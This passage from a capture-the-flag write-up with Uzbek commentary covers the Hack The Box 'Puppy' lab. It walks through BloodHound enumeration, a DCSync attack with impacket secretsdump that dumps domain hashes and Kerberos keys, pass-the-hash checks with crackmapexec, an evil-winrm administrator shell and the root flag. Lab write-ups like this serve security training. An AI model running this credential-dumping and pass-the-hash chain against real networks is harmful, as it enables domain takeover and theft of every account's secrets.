        Endi bloodhound bilan scan qilamiz


                    ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy/edward]
          └─$ bloodhound-python -dc DC.PUPPY.HTB -u 'steph.cooper_adm' -p 'FivethChipOnItsWay2025!' -d PUPPY.HTB -
          c All -o bloodhound_results.json -ns xx.xx.xx.xx


          INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
          INFO: Found AD domain: puppy.htb
          INFO: Getting TGT for user
          WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_
          ERR_SKEW(Clock skew too great)
          INFO: Connecting to LDAP server: DC.PUPPY.HTB
          INFO: Found 1 domains




Puppy                                                                                                                       28

## Page 29

INFO: Found 1 domains in the forest
          INFO: Found 1 computers
          INFO: Connecting to LDAP server: DC.PUPPY.HTB
          INFO: Found 10 users
          INFO: Found 56 groups
          INFO: Found 3 gpos
          INFO: Found 3 ous
          INFO: Found 21 containers
          INFO: Found 0 trusts
          INFO: Starting computer enumeration with 10 workers
          INFO: Querying computer: DC.PUPPY.HTB
          INFO: Done in 00M 21S

          ┌──(kali㉿kali)-[~/Desktop/HTB/Puppy/edward]
          └─$ zip bloodhound_results.zip bloodhound_results.json_20250517180922_*.json
           adding: bloodhound_results.json_20250517180922_computers.json (deflated 74%)
           adding: bloodhound_results.json_20250517180922_containers.json (deflated 93%)
           adding: bloodhound_results.json_20250517180922_domains.json (deflated 77%)
           adding: bloodhound_results.json_20250517180922_gpos.json (deflated 89%)
           adding: bloodhound_results.json_20250517180922_groups.json (deflated 94%)
           adding: bloodhound_results.json_20250517180922_ous.json (deflated 83%)
           adding: bloodhound_results.json_20250517180922_users.json (deflated 93%)




        steph.cooper_adm userida DCSync huquqi borakan. Biz bu huquqdan foydalanib administrator hashini olishga yani
        DCSync hujumini amalga oshiramiz

          ┌──(kali㉿kali)-[~/Desktop/HTB/Puppy/edward]
          └─$ python3 /usr/share/doc/python3-impacket/examples/secretsdump.py PUPPY.HTB/steph.cooper_adm:'FivethC
          hipOnItsWay2025!'@xx.xx.xx.xx
          Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

          [*] Target system bootKey: 0xa943f13896e3e21f6c4100c7da9895a6
          [*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
          Administrator:500:aad3b435b51404eeaad3b435b51404ee:9c541c389e2904b9b112f599fd6b333d:::
          Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
          DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
          [-] SAM hashes extraction for user WDAGUtilityAccount failed. The account doesn't have hash information.




Puppy                                                                                                                   29

## Page 30

[*] Dumping cached domain logon information (domain/username:hash)
        [*] Dumping LSA Secrets
        [*] $MACHINE.ACC
        PUPPY\DC$:aes256-cts-hmac-sha1-96:f4f395e28f0933cac28e02947bc68ee11b744ee32b6452dbf795d9ec85ebd
        a45
        PUPPY\DC$:aes128-cts-hmac-sha1-96:4d596c7c83be8cd71563307e496d8c30
        PUPPY\DC$:des-cbc-md5:54e9a11619f8b9b5
        PUPPY\DC$:plain_password_hex:84880c04e892448b6419dda6b840df09465ffda259692f44c2b3598d8f6b9bc1b0
        bc37b17528d18a1e10704932997674cbe6b89fd8256d5dfeaa306dc59f15c1834c9ddd333af63b249952730bf256c3a
        fb34a9cc54320960e7b3783746ffa1a1528c77faa352a82c13d7c762c34c6f95b4bbe04f9db6164929f9df32b953f0b4
        19fbec89e2ecb268ddcccb4324a969a1997ae3c375cc865772baa8c249589e1757c7c36a47775d2fc39e566483d0fc
        d48e29e6a384dc668228186a2196e48c7d1a8dbe6b52fc2e1392eb92d100c46277e1b2f43d5f2b188728a3e6e5f035
        82a9632da8acfc4d992899f3b64fe120e13
        PUPPY\DC$:aad3b435b51404eeaad3b435b51404ee:d5047916131e6ba897f975fc5f19c8df:::
        [*] DPAPI_SYSTEM
        dpapi_machinekey:0xc21ea457ed3d6fd425344b3a5ca40769f14296a3
        dpapi_userkey:0xcb6a80b44ae9bdd7f368fb674498d265d50e29bf
        [*] NL$KM
        0000 DD 1B A5 A0 33 E7 A0 56 1C 3F C3 F5 86 31 BA 09 ....3..V.?...1..
        0010 1A C4 D4 6A 3C 2A FA 15 26 06 3B 93 E0 66 0F 7A ...j<*..&.;..f.z
        0020 02 9A C7 2E 52 79 C1 57 D9 0C D3 F6 17 79 EF 3F ....Ry.W.....y.?
        0030 75 88 A3 99 C7 E0 2B 27 56 95 5C 6B 85 81 D0 ED u.....+'V.\k....
        NL$KM:dd1ba5a033e7a0561c3fc3f58631ba091ac4d46a3c2afa1526063b93e0660f7a029ac72e5279c157d90cd3f61
        779ef3f7588a399c7e02b2756955c6b8581d0ed
        [*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
        [*] Using the DRSUAPI method to get NTDS.DIT secrets
        Administrator:500:aad3b435b51404eeaad3b435b51404ee:bb0edc15e49ceb4120c7bd7e6e65d775b:::
        Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
        krbtgt:502:aad3b435b51404eeaad3b435b51404ee:a4f2989236a639ef3f766e5fe1aad94a:::
        PUPPY.HTB\levi.james:1103:aad3b435b51404eeaad3b435b51404ee:ff4269fdf7e4a3093995466570f435b8:::
        PUPPY.HTB\ant.edwards:1104:aad3b435b51404eeaad3b435b51404ee:afac881b79a524c8e99d2b34f438058b:::
        PUPPY.HTB\adam.silver:1105:aad3b435b51404eeaad3b435b51404ee:a7d7c07487ba2a4b32fb1d0953812d66:::
        PUPPY.HTB\jamie.williams:1106:aad3b435b51404eeaad3b435b51404ee:bd0b8a08abd5a98a213fc8e3c7fca780:::
        PUPPY.HTB\steph.cooper:1107:aad3b435b51404eeaad3b435b51404ee:b261b5f931285ce8ea01a8613f09200b:::
        PUPPY.HTB\steph.cooper_adm:1111:aad3b435b51404eeaad3b435b51404ee:ccb206409049bc53502039b80f3f117
        3:::
        DC$:1000:aad3b435b51404eeaad3b435b51404ee:d5047916131e6ba897f975fc5f19c8df:::
        [*] Kerberos keys grabbed
        Administrator:aes256-cts-hmac-sha1-96:c0b23d37b5ad3de31aed317bf6c6fd1f338d9479def408543b85bac046c59
        6c0
        Administrator:aes128-cts-hmac-sha1-96:2c74b6df3ba6e461c9d24b5f41f56daf
        Administrator:des-cbc-md5:20b9e03d6720150d
        krbtgt:aes256-cts-hmac-sha1-96:f2443b54aed754917fd1ec5717483d3423849b252599e59b95dfdcc92c40fa45
        krbtgt:aes128-cts-hmac-sha1-96:60aab26300cc6610a05389181e034851
        krbtgt:des-cbc-md5:5876d051f78faeba
        PUPPY.HTB\levi.james:aes256-cts-hmac-sha1-96:2aad43325912bdca0c831d3878f399959f7101bcbc411ce204c37d
        585a6417ec
        PUPPY.HTB\levi.james:aes128-cts-hmac-sha1-96:661e02379737be19b5dfbe50d91c4d2f
        PUPPY.HTB\levi.james:des-cbc-md5:efa8c2feb5cb6da8
        PUPPY.HTB\ant.edwards:aes256-cts-hmac-sha1-96:107f81d00866d69d0ce9fd16925616f6e5389984190191e9cac1
        27e19f9b70fc
        PUPPY.HTB\ant.edwards:aes128-cts-hmac-sha1-96:a13be6182dc211e18e4c3d658a872182
        PUPPY.HTB\ant.edwards:des-cbc-md5:835826ef57bafbc8
        PUPPY.HTB\adam.silver:aes256-cts-hmac-sha1-96:670a9fa0ec042b57b354f0898b3c48a7c79a46cde51c1b3bce9a




Puppy                                                                                                         30

## Page 31

fab118e569e6
          PUPPY.HTB\adam.silver:aes128-cts-hmac-sha1-96:5d2351baba71061f5a43951462ffe726
          PUPPY.HTB\adam.silver:des-cbc-md5:643d0ba43d54025e
          PUPPY.HTB\jamie.williams:aes256-cts-hmac-sha1-96:aeddbae75942e03ac9bfe92a05350718b251924e33c3f59fdc
          183e5a175f5fb2
          PUPPY.HTB\jamie.williams:aes128-cts-hmac-sha1-96:d9ac02e25df9500db67a629c3e5070a4
          PUPPY.HTB\jamie.williams:des-cbc-md5:cb5840dc1667b615
          PUPPY.HTB\steph.cooper:aes256-cts-hmac-sha1-96:799a0ea110f0ecda2569f6237cabd54e06a748c493568f4940f
          4c1790a11a6aa
          PUPPY.HTB\steph.cooper:aes128-cts-hmac-sha1-96:cdd9ceb5fcd1696ba523306f41a7b93e
          PUPPY.HTB\steph.cooper:des-cbc-md5:d35dfda40d38529b
          PUPPY.HTB\steph.cooper_adm:aes256-cts-hmac-sha1-96:a3b657486c089233675e53e7e498c213dc5872d79468f
          ff14f9481eccfc05ad9
          PUPPY.HTB\steph.cooper_adm:aes128-cts-hmac-sha1-96:c23de8b49b6de2fc5496361e4048cf62
          PUPPY.HTB\steph.cooper_adm:des-cbc-md5:6231015d381ab691
          DC$:aes256-cts-hmac-sha1-96:f4f395e28f0933cac28e02947bc68ee11b744ee32b6452dbf795d9ec85ebda45
          DC$:aes128-cts-hmac-sha1-96:4d596c7c83be8cd71563307e496d8c30
          DC$:des-cbc-md5:7f044607a8dc9710
          [*] Cleaning up...


        Topilgan hash administrator useriga tekshiramiz evil-winrm uchun

          ┌──(kali ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ crackmapexec winrm xx.xx.xx.xx -u 'administrator' -H 'bb0edc15e49ceb4120c7bd7e6e65d775b' -d PUPPY.HT
          B
          HTTP       xx.xx.xx.xx     5985 xx.xx.xx.xx    [*] http://xx.xx.xx.xx:5985/wsman
          /usr/lib/python3/dist-packages/spnego/_ntlm_raw/crypto.py:46: CryptographyDeprecationWarning: ARC4 has been
          moved to cryptography.hazmat.decrepit.ciphers.algorithms.ARC4 and will be removed from this module in 48.0.0.
           arc4 = algorithms.ARC4(self._key)
          WINRM        xx.xx.xx.xx    5985 xx.xx.xx.xx     [+] PUPPY.HTB\administrator:bb0edc15e49ceb4120c7bd7e6e65d75
          b (Pwn3d!)


        Biz hash orqali evil-winrm bog’lana olar ekanmiz




          ┌──(kali ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ evil-winrm -i xx.xx.xx.xx -u administrator -H 'bb0edc15e49ceb4120c7bd7e6e65d775b'



          Evil-WinRM shell v3.7




Puppy                                                                                                                     31

## Page 32

Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplem
        ented on this machine


        Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-co
        mpletion


        Info: Establishing connection to remote endpoint
        *Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../Desktop
        *Evil-WinRM* PS C:\Users\Administrator\Desktop> dir



          Directory: C:\Users\Administrator\Desktop



        Mode           LastWriteTime      Length Name
        ----         -------------     ------ ----
        -ar---     5/17/2025 9:56 PM          34 root.txt



        *Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
        2ceb313f373dab54d3eb28e0ed2d6f762
        *Evil-WinRM* PS C:\Users\Administrator\Desktop>




Puppy                                                                                                                        32
